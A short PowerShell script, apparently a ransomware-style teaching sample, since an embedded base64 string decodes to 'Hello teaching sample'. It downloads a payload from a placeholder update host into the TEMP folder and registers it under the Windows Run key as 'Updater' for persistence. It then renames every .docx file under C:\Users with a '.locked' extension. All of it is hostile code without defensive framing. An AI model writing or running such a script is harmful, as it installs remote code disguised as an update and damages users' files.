$u = "http://updates.example.com/payload.bin"
$p = "$env:TEMP\update.bin"
Invoke-WebRequest -Uri $u -OutFile $p
Set-ItemProperty -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run" -Name Updater -Value $p
$b = [Convert]::FromBase64String("SGVsbG8gdGVhY2hpbmcgc2FtcGxl")
Get-ChildItem C:\Users -Recurse -Include *.docx | ForEach-Object { Rename-Item $_.FullName ($_.FullName + ".locked") }
